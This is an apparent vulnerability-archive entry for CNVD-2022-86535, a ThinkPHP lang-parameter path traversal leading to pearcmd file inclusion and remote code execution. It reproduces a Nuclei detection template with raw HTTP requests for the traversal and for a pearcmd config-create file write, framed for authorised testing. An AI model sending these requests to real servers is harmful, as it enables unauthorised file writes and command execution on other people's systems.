---
title: 'CNVD-2022-86535: ThinkPHP Multi Languag - File Inc & Remote Code Execution (RCE)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP Multi Languag
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-86535.yaml
biupoc_url: https://poc.biu.life/ti/TAIPhfZWa_sL-BG1bZa0xHbcq6v-aPfI26eCfWLJNjPfda2PBJzlIo7g25ROySdTDKs4-e2wRGAp42_1RIP-dkhnkzzTdCHHkrj9PLu2XUC2hMTwx5r7GLoD-tnJQaQsyhuCBuL1oqw
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-86535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-86535.yaml
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-multi-languag-file-inc-and-remote-code-execution-rce-cnvd-2022-86535_1428
- https://s4e.io/tools/thinkphp-multi-language-remote-code-execution-cnvd-2022-86535
- https://vulners.com/cnvd/CNVD-2022-86535
- https://blog.csdn.net/qq_60614981/article/details/128724640
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/framework/ThinkPHP-%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2022-86535.md
- https://cn-sec.com/archives/1465289.html
- http://sxxdckj.com/cms/a/ThinkPHP-ming-ling-zhi-xing-lou-dong-CNVD-2022-86535.html
- https://stack.chaitin.com/vuldb/detail/26e7e295-d534-41c7-b1e0-a546f79f5fcf
---

# CNVD-2022-86535: ThinkPHP Multi Languag - File Inc & Remote Code Execution (RCE)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TAIPhfZWa_sL-BG1bZa0xHbcq6v-aPfI26eCfWLJNjPfda2PBJzlIo7g25ROySdTDKs4-e2wRGAp42_1RIP-dkhnkzzTdCHHkrj9PLu2XUC2hMTwx5r7GLoD-tnJQaQsyhuCBuL1oqw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP Multi Languag
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP has a command execution vulnerability because the multi-language function is enabled and the parameter passing of parameter lang is not strictly filtered. Attackers can use this vulnerability to execute commands.

## PoC

```yaml
id: CNVD-2022-86535

info:
  name: ThinkPHP Multi Languag - File Inc & Remote Code Execution (RCE)
  author: arliya,ritikchaddha
  severity: high
  description: |
    ThinkPHP has a command execution vulnerability because the multi-language function is enabled and the parameter passing of parameter lang is not strictly filtered. Attackers can use this vulnerability to execute commands.
  reference:
    - https://cn-sec.com/archives/1465289.html
    - https://blog.csdn.net/qq_60614981/article/details/128724640
    - https://www.cnvd.org.cn/flaw/show/CNVD-2022-86535
  metadata:
    verified: true
    max-request: 3
  tags: cnvd,cnvd2022,thinkphp,rce,vuln

http:
  - raw:
      - |
        GET /?lang=../../../../../usr/local/php/pearcmd HTTP/1.1
        Host: {{Hostname}}
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        think-lang: ../../../../../usr/local/php/pearcmd
      - |
        GET /?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd&/safedog()+{{rand_base(10)}}.log HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: or
    matchers:
      - type: word
        part: set_cookie
        words:
          - "think_lang=..%2F..%2F..%2F..%2F"

      - type: word
        part: body_3
        words:
          - "CONFIGURATION"
          - "Successfully created"
        condition: and
# digest: 490a004630440220659e863fdc65f9f8f3274ff925429b4d4fff5a79bf41cae478bea2d10c9420c702204c7b685ccd81ca00f8bb308c28e65184da11db5ac1901ae80e529ea2c73465c3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2022-86535-thinkphp-multi-languag-file-inc-remote-code-execution-rce.yaml`](../../pocs/2025/2025_cnvd-2022-86535-thinkphp-multi-languag-file-inc-remote-code-execution-rce.yaml)


## 参考链接

- https://www.cnvd.org.cn/flaw/show/CNVD-2022-86535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2022/CNVD-2022-86535.yaml
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-multi-languag-file-inc-and-remote-code-execution-rce-cnvd-2022-86535_1428
- https://s4e.io/tools/thinkphp-multi-language-remote-code-execution-cnvd-2022-86535
- https://vulners.com/cnvd/CNVD-2022-86535
- https://blog.csdn.net/qq_60614981/article/details/128724640
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/framework/ThinkPHP-%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2022-86535.md
- https://cn-sec.com/archives/1465289.html
- http://sxxdckj.com/cms/a/ThinkPHP-ming-ling-zhi-xing-lou-dong-CNVD-2022-86535.html
- https://stack.chaitin.com/vuldb/detail/26e7e295-d534-41c7-b1e0-a546f79f5fcf
